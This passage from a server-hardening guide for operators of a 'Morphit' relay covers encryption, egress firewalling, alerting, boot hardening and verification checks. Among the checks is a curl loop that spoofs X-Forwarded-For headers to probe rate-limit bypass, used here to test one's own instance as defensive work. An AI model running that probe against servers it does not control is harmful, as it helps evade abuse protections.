If the host could be physically stolen — VPS provider with
shared disks, on-prem hardware, anything you don't 100% trust
the supply chain on — encrypt the disk.  This is a setup-time
decision, not a post-hoc one (well, you CAN encrypt in-place
with cryptsetup-reencrypt, but it's a 12-hour ordeal you'd
rather avoid).

For VPS providers:

- **Vultr / Hetzner / DigitalOcean** — pick "encrypted disk" at
  provisioning time if offered.  If not, install Ubuntu via
  the provider's recovery/iso-boot path with full-disk
  encryption enabled in the installer.
- **AWS EC2** — enable EBS encryption at volume creation time
  (default-encrypt account-wide setting recommended).
- **Bare metal** — Ubuntu Server installer's "Use entire
  disk and set up encrypted LVM" option; pick a strong
  passphrase and store it offline.

The tradeoff: encrypted disk requires a passphrase at boot,
which means automated reboots no longer work without either
(a) a TPM that releases the passphrase to the kernel during
boot or (b) `dropbear-initramfs` so you can SSH in pre-boot
and unlock manually.

For a Morphit relay that processes signed BLURT broadcasts
and holds significant runway, the boot-passphrase friction is
worth it.  For a low-stakes secondary instance, default-
unencrypted-VPS is acceptable.

### 37.12 Backup encryption

`docs/RUN-A-MORPHIT-NODE.md` §8 documents daily DB backups
via `ops/backup/morphit-backup.sh`.  The script has built-in
support for two protections, both set in
`/etc/morphit/backup.env` (no script modification needed).

**Backups are plain text unless you give an age key.** The
install wizard has a step "Encrypt your daily backups
(recommended)": paste an age PUBLIC key made on your own
computer — the wizard gives the exact command, which saves the key
in your home folder under a name that includes your instance, e.g.
`age-keygen -o ~/morphit-backup-key-trade.example.org.txt`; pressing
Enter keeps plain-text backups (kept 30 days). `morphit-ops
upgrade` leaves the backups alone and asks nothing about them
(since v1.21.3: it used to offer to encrypt or delete them and
named that question after every upgrade until answered). To
encrypt later, set `AGE_RECIPIENT` in `backup.env` (below). To
restore an encrypted backup you need the secret key file:
`age -d -i ~/morphit-backup-key-<your instance>.txt morphit-<time>.sql.gz.age | gunzip | psql …`.
`morphit-ops health` counts an encrypted dump (`.sql.gz.age`) as a backup like a
plain one (before v1.21.7 it showed "Backups ✗ missing" on every node with
encrypted backups).
Push subscription rows are not in the dumps.

1. **Per-backup age encryption.**  Set `AGE_RECIPIENT=age1...`
   to the operator's age public key.  Every backup is then
   encrypted with `age -r "$AGE_RECIPIENT"` before being
   written to disk; the resulting filename ends in
   `.sql.gz.age` instead of `.sql.gz`.

   Generate the keypair OFF this host (laptop, vault host,
   hardware token):
   ```sh
   age-keygen -o ~/morphit-backup-key-<your domain>.txt
   ```
   (the name the setup wizard suggests). The line it prints
   after "Public key:" (`age1...`) is the public key; copy it into
   `/etc/morphit/backup.env`.  The
   matching PRIVATE key MUST stay off the morphit host — an
   attacker who roots the box should not be able to decrypt
   your offsite backups.

2. **Off-host push.**  Set
   `REMOTE_DESTINATION=user@backup-host:/morphit/` (any
   rsync-compatible target) and optionally
   `SSH_KEY=/etc/morphit/backup-ssh-key`.  Every backup
   is then rsync'd off this host immediately after the
   local write.  rsync errors are warned but non-fatal —
   the local copy remains the source-of-truth.

**Placeholder-value guardrail:** if either
`AGE_RECIPIENT` or `REMOTE_DESTINATION` still contains a
placeholder marker (`REPLACE`, `XXXXX`, `example.com`,
`CHANGE_ME`), the script SKIPS that feature and logs a
journald warning rather than silently shipping plaintext
to a bogus host or producing unencrypted backups operators
believed were encrypted.  An operator following the
Ansible defaults (which leave both empty) gets local-only
plaintext backups — no silent leak.

To verify a backup is genuinely encrypted, try to read it
WITHOUT the age private key:
```sh
zcat /home/morphit/backups/morphit-20260523-040000.sql.gz.age 2>&1 | head
# Expected: gzip: stdin: not in gzip format
#   (because the bytes are age-encrypted, not gzipped)

age --decrypt -i ~/morphit-backup-key-<your domain>.txt \
    /home/morphit/backups/morphit-20260523-040000.sql.gz.age \
  | zcat | head
# Expected: real SQL dump content.
```

### 37.13 Outbound network policy

Morphit's services initiate outbound connections to:

- Blurt RPC nodes (default `https://rpc.blurt.blog:443`,
  others — see §22)
- The Tor network, through the local Tor daemon: the indexer reaches the
  BTC / XMR fee explorers and the Haveno / Bisq pricenodes as `.onion`
  services (§40.4a) — no clearnet host is needed for fee checks or BTC/XMR
  prices
- Clearnet Bitcoin block explorers (the canary script; the BTC fee
  verifier only as a fallback, never on a zero-clearnet node)
- Clearnet Monero explorers / public nodes (the XMR fee verifier, only as a
  fallback, never on a zero-clearnet node)
- Price and FX APIs: `api.blurt.blog` and `cexius.com` (BLURT), and the clearnet price / FX
  aggregators of §13 only as a fallback, never on a zero-clearnet node
- The relay's chain-broadcast endpoint (Blurt p2p / RPC)
- An RSS feed for canary news entropy

UFW's default-allow-outbound is fine for normal operation, but
"egress-deny by default with explicit allowlist" is the
strictest posture.  This is a high-friction defense — most
operators skip it because it breaks `apt upgrade`, npm installs,
and ad-hoc debugging — but it dramatically reduces the value
of a low-priv compromise (an attacker who got code execution as
the `morphit` user can't open a reverse shell to their C2 if
outbound is restricted).

If you want to apply it:

```sh
# Deny all outbound by default
sudo ufw default deny outgoing

# Allow DNS (most providers' resolver)
sudo ufw allow out 53/udp
sudo ufw allow out 53/tcp

# Allow NTP
sudo ufw allow out 123/udp

# Allow HTTPS (for Blurt RPC, BTC/XMR explorers, RSS feeds, npm)
sudo ufw allow out 443/tcp

# Allow Blurt p2p (default 9999, varies)
# sudo ufw allow out 9999/tcp

# Allow SSH out (so you can clone git repos via ssh:// and run
# operator-side scripts that call out)
sudo ufw allow out 22/tcp

# Allow SMTP if you use a relay for alerts (587 = STARTTLS)
sudo ufw allow out 587/tcp

# Apply
sudo ufw reload
```

Be ready to temporarily relax this for `apt upgrade` etc.
that hit non-443 mirrors:

```sh
sudo ufw default allow outgoing  # temporary
sudo apt upgrade
sudo ufw default deny outgoing
sudo ufw reload
```

**Recommended posture for Morphit:** apply the egress allowlist
on the relay host (high-value target, narrow scope of legitimate
outbound) but skip it on the indexer host (broad legitimate
outbound to RPC nodes, explorers, etc., where allowlist
maintenance becomes a chore).

### 37.13a What this server contacts, and why

Morphit relies on no outside service unless it is needed. If one goes down,
Morphit keeps working. Everything a clearnet node still contacts by itself:

| Contacts | Why | To turn it off |
|---|---|---|
| The Blurt RPC pool (six clearnet nodes, fourteen `.onion`/`.b32.i2p`) | The marketplace lives on the Blurt chain | Run your own blurtd and list only it (`MORPHIT_INDEXER_RPC_ENDPOINTS`, `MORPHIT_RELAY_BLURT_RPC`) |
| Let's Encrypt (`acme-v02.api.letsencrypt.org`), from the host's certbot | The browser-trusted certificate; only when a renewal is due | Bring your own certificate and disable `certbot.timer` |
| Ubuntu's apt mirrors (and Docker's / NodeSource's repositories) | Security updates | Point apt at your own mirror |
| NTP (chrony's default pools) | A correct clock (TLS, signatures) | Your own time source in `/etc/chrony/chrony.conf` |
| Other Morphit instances | Federation | — (that is how instances find each other) |
| `git.agorise.net` (the release check, twice a day, only when this node's own indexer holds no release record; the main menu, only when that record does not answer; and upgrades) and `registry.npmjs.org` (upgrades) | Morphit's own release check; a new release's dependencies | `sudo systemctl disable --now morphit-release-monitor.timer` (until the next upgrade, which turns it on again); upgrade from the offline bundle |
| The Tor network; I2P routers (and i2pd's reseed servers at first start) | Your `.onion` and `.b32.i2p` addresses | Do not run Tor / i2pd |
| IPFS bootstrap peers and the public DHT | Seeding the release so other nodes can upgrade from you | `sh ops/ipfs/morphit-ipfs-privacy.sh apply-hidden` (as the ipfs user) |
| Browser push services (Google, Mozilla, Apple, Microsoft) | Push notifications; the browser chose the service | Empty `MORPHIT_RELAY_VAPID_SUBJECT` |
| Price / FX sources (onion pricenodes first) and BTC/XMR explorers (onion first) | Fiat display; BTC/XMR fee checks | `MORPHIT_INDEXER_PRICE_FEED_ENABLED=false`, `MORPHIT_INDEXER_FX_FEED_ENABLED=false`; empty explorer lists turn that fee method off |
| Docker Hub | Only when an image is not on the box yet (install, upgrade). A zero-clearnet node never pulls from its own address: during an upgrade it pulls only when Docker's own proxy is Tor (or loads the image from `vendor/docker/` when a bundle you built carries it). The frontend's nginx base also comes through Tor, fetched without Docker and every piece checked against the pinned digest (since v1.24.7), on a zero-clearnet node whose Docker does not pull through Tor and on a server Docker Hub refuses (its `https://registry-1.docker.io/v2/` answers 403 instead of 401, as it does for some networks and countries); otherwise the node keeps the image it has and says so | Load the images yourself (`docker load`) |
| snapd's store, Ubuntu Pro's status check | Kept for installed snaps / an attached Pro subscription | If you use neither: `sudo systemctl mask snapd.service snapd.socket snapd.seeded.service ua-timer.timer` |

Only when you turn them on: your Matrix homeserver (alert bot), your mail
smarthost (alert mail), an IP-echo service and your DNS provider (DDNS), and
Trivy's vulnerability database (the image-scan monitor).

Turned off by Morphit (fresh installs, and `morphit-ops upgrade` on installed
servers):
- **BunkerWeb**: BunkerNet, DNSBL, the black/white/grey lists, reverse scan,
  the anonymous report, third-party captchas, its own ACME client, and the
  daily jobs that no setting controls (db-ip.com GeoIP, the api.github.com
  release check, assets.bunkerity.com Pro plugins). §32 has the details.
  Its metrics store (the last 100 blocked requests, with addresses and URLs)
  is off too (`USE_METRICS=no`).
- **Kubo**: AutoConf (`conf.ipfs-mainnet.org`), HTTP routing and IPNS
  publishing (`cid.contact`, `delegated-ipfs.dev`), DoH resolvers, telemetry
  and AutoTLS.
- **Ubuntu**: motd news (`motd.ubuntu.com`), apt's Ubuntu Pro news,
  fwupd's firmware-metadata refresh, pollinate (`entropy.ubuntu.com`) and
  the release-upgrade check shown at login (`changelogs.ubuntu.com`;
  `Prompt=never` in `/etc/update-manager/release-upgrades`). To move to a
  new Ubuntu release later, set `Prompt=lts` there and run
  `sudo do-release-upgrade` (on the server).
- **rkhunter**: its weekly data-file download (`rkhunter --update`) is off on
  every node (`CRON_DB_UPDATE="false"`); the weekly scan and its mailed
  report stay. Its data files come with the Ubuntu package and are updated
  by apt.

What turning BunkerWeb's blacklist off costs. Its blacklist looks up the
reverse DNS of every visitor whenever it is on, even with an empty list, so
it stays off. Blocks by **IP address or network** still work, from local
data: `morphit-ops upgrade` moves an existing `BLACKLIST_IP` list into an
nginx rule (`CUSTOM_CONF_SERVER_HTTP_morphit_ip_blocks=deny 198.51.100.7; deny 203.0.113.0/24;`
in `/etc/bunkerweb/bunkerweb.env`; add or remove `deny <address-or-network>;`
entries there, then recreate the containers on the server with
`sudo docker compose up -d --force-recreate` in the BunkerWeb compose
directory, since `docker restart` keeps the old environment). There are no blocks by **country**: no Morphit
instance turns visitors away by country ("Advanced WAF rule tuning", item 4). Blocks by **ASN**,
reverse DNS, user agent and URL are no longer available; the upgrade names
any such list it finds on your server.

A **zero-clearnet** node reaches no internet host from its own address
except the Tor network and I2P routers. A firewall rule
(`morphit-tor-egress.sh`) lets only Tor and i2pd out to the internet, and
everything above that it still needs (apt, the Blurt RPC, npm, the clock)
goes through Tor. The **local network** stays reachable for every program:
RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`) and IPv6 ULA
(`fc00::/7`) — Morphit treats those addresses as local (a LAN homeserver or
peer given as an IP address, a NAS, your own laptop). Loopback, the Docker
bridges, DHCP, IPv6 neighbour discovery and link-local (`169.254.0.0/16`,
`fe80::/10`) stay allowed so the box keeps its address.

**DNS goes nowhere but loopback.** DNS (TCP and UDP port 53, and
DNS-over-TLS on 853) is refused to every address except loopback, over
IPv4 and IPv6, from every program — Tor, i2pd and the containers included —
whether the resolver is on the internet, on the LAN or link-local (home
routers often advertise their `fe80::` address as the resolver). Any
resolver off the box would pass the names on to the internet, and nothing on
a tor-only node needs one: Tor resolves names at its exit, and i2pd hands
its reseed host name to Tor. A resolver on the box itself (systemd-resolved
on `127.0.0.53`) is still asked and gets no answer. A LAN machine that
relays to the internet for you (a proxy you set up) would carry traffic out;
that one is yours to avoid.

### 37.14 Operator alerting — outbound email

**Out of the box a node sends no email.** Alert mail leaves the box
only when a real SMTP relay and address are set in the Ansible
`group_vars` (never on a tor-only node). Otherwise Postfix delivers
locally only, AIDE and rkhunter results stay in
`/var/log/morphit/aide-check.log` and `/var/log/morphit/rkhunter-check.log`,
and fail2ban bans without mailing anyone (no mail, no whois lookup of
banned addresses). The Matrix bot (§16) is the alert channel that
works without mail. Configure mail only if you want it — and never on
a tor-only node, where SMTP would be clearnet traffic from your
server's address.

Most of the alerting hooks in §16 (operator-account balance),
§37.6 (auditd), §37.9 (AIDE), and §31 (backup) reference
sending mail.  Configure outbound SMTP once:

```sh
# Lightweight: msmtp, a single-user SMTP relay (no full
# postfix install needed).
sudo apt install -y msmtp msmtp-mta mailutils

# Edit /etc/msmtprc:
sudo tee /etc/msmtprc > /dev/null <<'MSMTP'
defaults
auth           on
tls            on
tls_starttls   on
tls_trust_file /etc/ssl/certs/ca-certificates.crt
logfile        /var/log/msmtp.log

account        morphit-alerts
host           smtp.gmail.com
port           587
from           morphit-alerts@<your-domain>
user           morphit-alerts@<your-domain>
password       <app-specific-password>

account default : morphit-alerts
MSMTP

# Permissions: msmtp refuses to run if /etc/msmtprc is readable
# by non-root.
sudo chmod 0600 /etc/msmtprc

# Test:
echo "test from $(hostname)" | mail -s "morphit alert test" your-pager@example.com
```

Caveats:

- Don't put the SMTP password in version control.
- Use an "app-specific" or service-account password, not your
  primary email account password (so a host compromise doesn't
  give the attacker your email).
- Consider a dedicated alerting domain — `alerts@morphit.example`
  with a sieve rule to highlight messages from each of your
  operator hosts.

Once configured, every other section's `mail -s ...` invocation
just works.

### 37.15 Rootkit / malware scanners (optional)

`rkhunter` and `chkrootkit` scan for known signatures of
common rootkits.  False-positive heavy on a non-stock system,
but cheap to run weekly:

```sh
sudo apt install -y rkhunter chkrootkit
sudo rkhunter --propupd        # baseline current state (its data files come with the package; no download)
# Schedule:
echo '30 4 * * *  root  /usr/bin/rkhunter --check --skip-keypress 2>&1 | mail -s "rkhunter on $(hostname)" your-pager@example.com' \
  | sudo tee /etc/cron.d/rkhunter-morphit
```

For a paranoid operator: `clamav` for full antivirus.  Heavy
(50-200MB RAM resident) but catches things rkhunter doesn't.
Optional — most Linux compromises are command-line tools an AV
won't recognize.

### 37.16 GRUB / boot hardening

If physical access is in your threat model (on-prem hardware,
colo, anything with a console you don't control), a GRUB
password prevents boot-time `init=/bin/bash` recovery:

```sh
sudo grub-mkpasswd-pbkdf2
# Enter and confirm a strong passphrase.  Copy the
# `grub.pbkdf2.sha512.10000.<long hash>` output line.

# Edit /etc/grub.d/40_custom:
sudo tee -a /etc/grub.d/40_custom > /dev/null <<'GRUB'
set superusers="morphit-boot"
password_pbkdf2 morphit-boot grub.pbkdf2.sha512.10000.<paste your hash here>
GRUB

# Edit /etc/grub.d/10_linux to allow the default boot entry to
# run UNLOCKED (otherwise every reboot prompts for the
# passphrase, which is fine if that's what you want):
sudo sed -i 's/CLASS="--class gnu-linux/CLASS="--unrestricted --class gnu-linux/' /etc/grub.d/10_linux

sudo update-grub
```

Result: normal boot proceeds without prompt; editing the boot
entry (the only path to passing `init=/bin/bash`) requires the
passphrase.

Skip this on a remote VPS — you have no console anyway, and
the boot passphrase just becomes operational friction.

### 37.17 Operator account password discipline

Even with key-only SSH, the OS-level operator account has a
password (used for sudo).  Strengthen:

```sh
# /etc/security/pwquality.conf — minimum quality bar
sudo tee -a /etc/security/pwquality.conf > /dev/null <<'PWQ'
minlen = 14
minclass = 3
maxrepeat = 3
maxsequence = 3
gecoscheck = 1
dictcheck = 1
PWQ

# /etc/login.defs — password aging
sudo sed -i 's/^PASS_MAX_DAYS\t.*/PASS_MAX_DAYS\t365/' /etc/login.defs
sudo sed -i 's/^PASS_MIN_DAYS\t.*/PASS_MIN_DAYS\t1/'   /etc/login.defs
sudo sed -i 's/^PASS_WARN_AGE\t.*/PASS_WARN_AGE\t14/' /etc/login.defs
```

PAM picks up pwquality.conf for `passwd` calls.  Existing
passwords aren't immediately rotated — set a reminder for
yourself to rotate within 30 days of applying this.

### 37.18 Final checklist — what an attacker would try, and your defense

| Attack | Defense | Section |
|---|---|---|
| SSH brute-force | Key-only + fail2ban + AllowUsers | 37.1, 34 |
| Stolen SSH key from operator laptop | MaxAuthTries + key passphrase + revocation drill | 37.1, 7 |
| Kernel privilege escalation via known CVE | unattended-upgrades + needrestart | 37.2 |
| Local kernel exploit needing kernel info disclosure | dmesg/kptr restrict + perf_event_paranoid | 37.3 |
| /tmp dropper + chmod+x exploit | tmp/dev/shm noexec | 37.4 |
| Service compromise → host takeover | each service under its own user (`morphit-indexer`, `morphit-relay`) with an empty capability set and ProtectSystem=strict | 37.5 |
| Persistence via cron / authorized_keys / systemd | auditd watches on each | 37.6 |
| AppArmor escape | (limited applicability — we run unconfined Node) | 37.7 |
| Postgres password sniff via MD5 | scram-sha-256 | 37.8 |
| File tampering after compromise | AIDE nightly diff + offsite baseline | 37.9 |
| Secret leak from world-readable .env | 0640 root:morphit + age encryption | 37.10 |
| Disk theft | LUKS full-disk encryption | 37.11 |
| Backup theft → offline crack | age-encrypted backups (only if you gave an age key; plain text otherwise) | 37.12 |
| Reverse-shell exfiltration | UFW egress allowlist — manual: the playbook only prints advice (tor-only nodes do get an enforced egress rule) | 37.13 |
| Silent-failure of any of the above | Matrix alerts; alert mail only if you configure an SMTP relay | 37.14 |
| Known rootkit signature | rkhunter weekly | 37.15 |
| Console-level recovery / init=/bin/bash | GRUB password — manual: the playbook only prints advice | 37.16 |
| Sudo password brute | pwquality + login.defs | 37.17 |
| Name-squatting brand grab | Layer 7 high-value name policy | 18, 38 |
| Name-squatting enumeration | Layer 8 sequential pattern detector | 18, 38 |
| Bot signup flood | Altcha PoW + per-IP spacing + BunkerWeb rate limits | 18, 32 |
| Forged X-Forwarded-For for rate-limit bypass | trusted-proxy IP allowlist | 32 |
| Mass account creation drain | global daily ceiling + LOW_BALANCE alert | 18 |

If your threat model warrants it, also consider:

- A dedicated **bastion host** that's the only thing allowed
  to SSH into the production host (UFW: deny SSH from anywhere
  except the bastion's IP).
- A **separate read-replica Postgres** for query-heavy
  analytics so the production database serves only the
  indexer's writes.
- **Hardware security keys** (YubiKey) for SSH instead of
  on-disk private keys.
- **Audit-log shipping** to a separate "log host" so an
  attacker who roots the production box can't tamper with
  the evidence trail.
- **2-of-3 multisig BLURT operator accounts** — operationally
  more friction but a single key compromise no longer drains
  the relay (currently aspirational; tracked in
  the project backlog).

**These are NOT requirements.** §37.1 through §37.17 alone put
you well above 95% of self-hosted Linux servers on the public
internet.  Apply them in order, test each, and stop when you
hit your operational risk tolerance.

### 37.19 Verification checklist — prove each defense actually fires

A hardening pass that wasn't verified isn't a hardening pass.
Ansible reporting success, a service starting cleanly, an
sshd reload not throwing an error — none of these prove the
defense itself works.  Each check below is a concrete command
that fails fast if the corresponding subsection didn't take
effect.

Run from your laptop unless noted; "host" means the morphit
server.

**SSH posture (§37.1):**

```sh
# Root login disabled
ssh root@host                 # should fail: "Permission denied (publickey)"

# Password auth disabled
ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    youruser@host             # should fail: "Permission denied"

# Verify the actual sshd_config the daemon is running with
ssh youruser@host sudo sshd -T | grep -E '^(permitrootlogin|passwordauthentication|kbdinteractiveauthentication)'
# Expect: permitrootlogin no
#         passwordauthentication no
#         kbdinteractiveauthentication no
```

**Network surface (§34, §37.13):**

```sh
# Only expected ports should be open externally
nmap -Pn -p 1-65535 host      # expect: 22, 80, 443 — and 4001 (tcp+udp, IPFS swarm) on a box that hosts IPFS

# Postgres NOT reachable externally (§37.8)
psql -h host -U morphit_indexer -d morphit_indexer
# expect: connection timeout, NOT a password prompt
```

**Trusted-proxy CIDR (§32) — the asymmetric footgun:**

From an IP NOT in `MORPHIT_RELAY_TRUSTED_PROXY_IPS`, send a
spoofed X-Forwarded-For and verify the relay does NOT trust it
for rate-limiting purposes.  Easiest way: hit a rate-limited
endpoint from your real IP, then hit it again with a spoofed
XFF claiming a different IP; the second request should be
rate-limited too (proving the relay is reading the socket
peer, not the XFF):

```sh
# The name-availability check allows 60 requests a minute per
# client network (MORPHIT_RELAY_AVAILABILITY_RATE_PER_MIN).
# Send 70 within a minute, each claiming a different address:
for i in $(seq 1 70); do
    curl -s -o /dev/null -w '%{http_code}\n' -X POST \
         -H 'content-type: application/json' \
         -H "X-Forwarded-For: 198.51.100.$i" \
         -d '{"name":"zzzzverify"}' \
         https://yourinstance.example/relay/v1/account/availability
done | sort | uniq -c
# Expect: some 429s (the last ~10), NOT 70 × 200.
```

The relay sends no rate-limit headers; the `429` status is the
signal. If every request returns 200,
your trusted-proxy CIDR is too wide, or a proxy in front of the
relay is passing the visitor's own `X-Forwarded-For` through (see
"Relay client IP (v1.18.0)"). Either way, any user can forge XFF
to bypass rate limiting. Before v1.18.0 this check failed on every
stock install, because the relay read the leftmost entry.

**Secrets file hygiene (§37.10):**

```sh
ssh host 'ls -l /etc/morphit/'
# Expect: env files 0640, owned by root:morphit
#         keystore 0640, owned by root:morphit-relay
#         directory itself 0750 root:morphit
```

**Service state (§37.6, §37.9, §37.14, §34):**

```sh
ssh host 'sudo systemctl is-active auditd fail2ban morphit-relay morphit-indexer'
# Expect: active × 4

ssh host 'sudo systemctl list-timers | grep -E "morphit-backup|certbot"'
# Expect: both timers scheduled, next run within the configured window

ssh host 'sudo aide --check' | head -5
# Expect: "AIDE found NO differences" or matching the count from
# the initial baseline.  Mismatch = something changed since baseline.

ssh host 'sudo ufw status'
# Expect: Status: active, with the expected ALLOW rules

ssh host 'sudo fail2ban-client status sshd'
# Expect: Currently failed: <small number>; ban list visible
```

**Squatter defense (§38.7) — the env vars are actually loaded:**

```sh
ssh host 'sudo systemctl show morphit-relay -p Environment | tr " " "\n" | grep MORPHIT_RELAY_'
# OR if /etc/morphit/relay.env is the EnvironmentFile:
ssh host 'sudo grep -E "SIGNUP_DAILY_CEILING|CREATE_SPACING_MINUTES|ALTCHA_TRIGGER_COUNT|ALTCHA_MAXNUMBER|HIGHVALUE_NAME_POLICY|HIGHVALUE_SHORT_NAME_THRESHOLD|SEQUENTIAL_DETECTOR_ENABLED|SEQUENTIAL_THRESHOLD|SEQUENTIAL_WINDOW_MS|SEQUENTIAL_MIN_PREFIX" /etc/morphit/relay.env'
# Expect: 10 lines matching the §38.7 diamond-hardened values.

# Confirm the relay actually parsed them (there is no limits
# endpoint): journalctl shows the relay logging its loaded
# config on boot:
ssh host 'sudo journalctl -u morphit-relay --since "1 hour ago" | grep -E "ceiling|altcha|sequential"'
```

**Backup actually wrote + actually went off-host (§31, §37.12):**

```sh
# Local backup dir has recent backups
ssh host "ls -la $(grep BACKUP_DIR /etc/morphit/backup.env | cut -d= -f2 | tr -d \"'\")"

# Off-host destination has them too
ssh backups@your-backup-host 'ls -la /morphit/' | head -10
# Expect: recent .age files; size > 0; mtime within the last 24h

# Spot-test decryption with the age key (NOT on the morphit host!)
age -d -i /path/to/backup.key /tmp/sample-backup.sql.gz.age | head
# Expect: the start of a pg_dump (-- PostgreSQL database dump --)
```

**Application surface — relay + indexer respond + serve the right
JSON:**

```sh
curl -sf https://yourinstance.example/v1/instance | jq '.disabled_assets'
# Expect: an array (may be empty); confirms the indexer is up,
# /v1/instance is responding, and the disabled_assets field is
# wired.

curl -sf https://yourinstance.example/relay/v1/health
# Expect: 200 + JSON; confirms BunkerWeb is proxying to the relay
# and the relay is alive.
```

If any check above fails, fix that subsection before moving on
— a partial hardening pass with one broken layer is worse than
honest about the gap, because operational decisions will be
made assuming the layer is in place.

### 37.20 Active-key defense-in-depth — beyond the OS baseline

Subsections 37.1–37.19 above harden the **operating system** the
relay runs on.  This subsection layers on top: even after the OS
baseline is in place and verified, the active key still sits in
the relay's process memory and on disk (encrypted).  The items
below add successive layers above the OS so that compromise of
the OS itself doesn't immediately mean compromise of the key.

Each item declares: **why it helps**, **what it costs**, and
**when it makes sense to add it**.  The ordering is roughly by
value-per-effort — early items are cheap and high-value; later
items are operationally heavier but raise the ceiling further.

**The baseline starting point assumed by this subsection:**

- §3 sealed passphrase with `systemd-creds` (unattended unlock,
  sealed to this host's key)
- §37.5 systemd process / capability hardening (`PrivateTmp`,
  `ProtectSystem=strict`, an empty capability set, its own
  `morphit-relay` user)
- §37.7 AppArmor — a manual step: Morphit does not ship a
  per-service profile yet, and the playbook only prints advice
  for it
- §37.10 secrets-file hygiene (keystore `0640 root:morphit-relay`,
  AIDE-monitored via §37.9)
- §3 in-process key-handling discipline (KDF buffer zeroed
  after use, decrypted WIF only in JS string scope)

Do not start on the items below until the baseline is in place
and the §37.19 verification checklist passes.  Layering
defense on top of a broken baseline is wasted effort.

#### 37.20.1 — YubiKey HMAC-SHA1 challenge-response as boot passphrase

**Why it helps.**  Today the passphrase is sealed with
`systemd-creds` to this host's credential key (no TPM) and the
relay unlocks unattended, so an attacker with hypervisor access
to the VPS, or a copy of its disk, holds everything needed to
unseal it.  Adding
a YubiKey challenge-response step means the relay literally
cannot decrypt its envelope without the physical YubiKey
inserted in a USB port.  The challenge lives in the boot
script; the YubiKey computes HMAC-SHA1(challenge, slot-2-secret)
and the result is the passphrase.

**What it costs.**

- Hardware: $45 for a YubiKey 5 (USB-A or USB-C variant — either
  works; YubiKey 5 NFC also works if you want the NFC option).
  Order TWO.  One stays plugged into the server; one is the
  backup, stored offline in a safe.  Both keys must be
  programmed with the SAME slot-2 secret so they're
  interchangeable.
- Setup time: ~1 hour.  Mostly programming the YubiKey slot via
  `ykman` + writing the unlock script that calls `ykchalresp`
  and hands the result to the relay through tmpfs.
- Operational change: at boot, the relay won't come up until
  the YubiKey is plugged in.  This means **unplanned reboots
  require physical access** (or a known-trusted remote-KVM
  with KVM-over-IP smart-card passthrough).  Plan accordingly.

**When it makes sense.**  As soon as the relay is on a
production server you don't physically touch daily.  The
defense is strongest precisely when the operator is NOT in the
data center — which is when remote reboots are the threat.

**Operational caveat — paper backup of the challenge response.**
Program the YubiKey slot-2 secret OFF-DEVICE first (compute the
secret on your laptop with `dd if=/dev/urandom bs=20 count=1 |
xxd -p`), then load it into both YubiKeys.  Mail an envelope
containing the hex secret to yourself (paper, multi-location).
A lost-AND-stolen pair of YubiKeys is not fatal: regenerate
from the paper backup onto new YubiKeys.

**Source.**  No code change required, but it replaces the sealed
credential, so set it up in this order and test it on your box
before you rely on it:

1. Make the YubiKey response the keystore passphrase. On the server,
   with the YubiKey plugged in, first print the response:
   `ykchalresp -2 "$(cat /etc/morphit/yubikey-challenge)"`. Then run
   `sudo morphit-ops edit-active-key`, paste the same active key the
   relay uses now (it is checked against the chain), answer **No** to
   **Keep the same unlock passphrase?**, and enter the YubiKey response
   as the new passphrase (twice). The Tor / I2P / Lokinet address key
   files, encrypted with the same passphrase, are moved to the new one
   too.
2. Remove the sealed copy that command writes, so the passphrase
   no longer exists on disk:
   `sudo shred -u /etc/morphit/relay_passphrase.cred`.
3. Point the relay at a file in `/run` (tmpfs) instead, with a
   drop-in (`sudo systemctl edit morphit-relay`):

   ```ini
   [Service]
   # Clear the sealed credential and read the passphrase from tmpfs.
   LoadCredentialEncrypted=
   LoadCredential=relay_passphrase:/run/morphit/relay_passphrase
   ```

4. Stop enabling the relay at boot (`sudo systemctl disable
   morphit-relay`): it now starts only through the script below.

The unlock script, run by the operator at boot:

```bash
#!/bin/sh
# /usr/local/sbin/morphit-relay-unlock-with-yubikey.sh
# Touch the YubiKey when its LED blinks. The response is the
# keystore passphrase; it is written to tmpfs only for the moment
# systemd copies it into the service's credentials, then removed.

set -eu

CHALLENGE_FILE=/etc/morphit/yubikey-challenge
PASS_FILE=/run/morphit/relay_passphrase

if [ ! -f "$CHALLENGE_FILE" ]; then
  echo "ERROR: $CHALLENGE_FILE missing — see §37.20.1" >&2
  exit 1
fi

install -d -m 0700 /run/morphit
umask 077
ykchalresp -2 "$(cat "$CHALLENGE_FILE")" | tr -d '\n' > "$PASS_FILE"

systemctl start morphit-relay
rm -f "$PASS_FILE"
echo "✓ morphit-relay started"
```

#### 37.20.2 — `mlock` + `MADV_DONTDUMP` on the decrypted-key buffer

**Why it helps.**  Standard process-memory hygiene above the
existing memzero-after-use pattern.  `mlock()` pins the live
key page in RAM so the kernel cannot page it to swap (where it
would persist after process termination unless swap is
encrypted).  `madvise(MADV_DONTDUMP)` marks the page as
excluded from coredumps — defense in depth alongside
`fs.suid_dumpable=0` from §37.3 and `LimitCORE=0` from
§37.5.  Together they harden against: (a) post-compromise
swap-scraping, (b) any accidental coredump path that §37.3
missed, and (c) `ptrace`-based memory inspection from a
non-root process running as `morphit-relay`.

**What it costs.**

- Code: ~15 lines in `apps/relay/src/crypto/keyEnvelope.ts`.
  Wrap the decrypted-WIF buffer's lifecycle with libsodium's
  `sodium_mlock()` + `sodium_munlock()`, which call
  `mlock()`/`madvise(MADV_DONTDUMP)` under the hood (and
  `memzero` on `munlock()`).
- Capability: needs `CAP_IPC_LOCK` for the relay process.  Add
  `AmbientCapabilities=CAP_IPC_LOCK` and
  `CapabilityBoundingSet=CAP_IPC_LOCK` to the morphit-relay
  systemd unit (these go alongside the existing §37.5
  capability lockdown).
- Runtime overhead: negligible (a single 32-byte page locked
  for the lifetime of the relay).

**When it makes sense.**  Now.  This is a code change in the
relay's crypto layer that costs an afternoon and tightens the
process-memory model regardless of any OS-level defense state.

**Verification.**

```sh
# From the morphit-relay user, with the relay running:
sudo -u morphit-relay cat /proc/$(pgrep -f morphit-relay)/status | grep -E 'VmLck|CoreDumping'
# Expect:
#   VmLck:    4 kB           (or some multiple of page size)
#   CoreDumping: 0
```

#### 37.20.3 — Out-of-band signature alerts (first 4-6 weeks of operation)

**Why it helps.**  This is a proposal, not a shipped feature: the
matrix-bot today alerts on the events in its table (§16), not on
every chain op the relay broadcasts. Built as described below, it
would DM the operator on every op the relay signs. Each DM would
include: monotonic sequence number, op type
(`account_create` / `transfer` / `custom_json`),
recipient account (for transfers), BLURT amount (for
transfers), and timestamp.  The operator sees in real time
whether anything anomalous gets signed.  Catches compromise
